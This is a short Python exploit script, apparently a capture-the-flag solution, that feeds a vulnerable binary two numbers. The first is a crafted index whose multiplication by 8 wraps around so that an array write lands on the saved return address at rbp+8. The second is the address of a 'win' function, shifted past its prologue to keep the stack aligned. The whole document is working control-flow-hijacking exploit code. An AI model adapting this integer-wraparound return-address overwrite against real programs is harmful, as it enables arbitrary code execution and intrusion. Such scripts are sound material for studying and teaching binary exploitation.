import sys
idx = 0x103 - (1 << 61)   # array + idx*8 wraps to rbp+8 (saved RIP)
win = 0x401236 + 5        # skip endbr64+push rbp for stack alignment
sys.stdout.write("%d\n%d\n" % (idx, win)); sys.stdout.flush()
sys.stderr.write(sys.stdin.read())
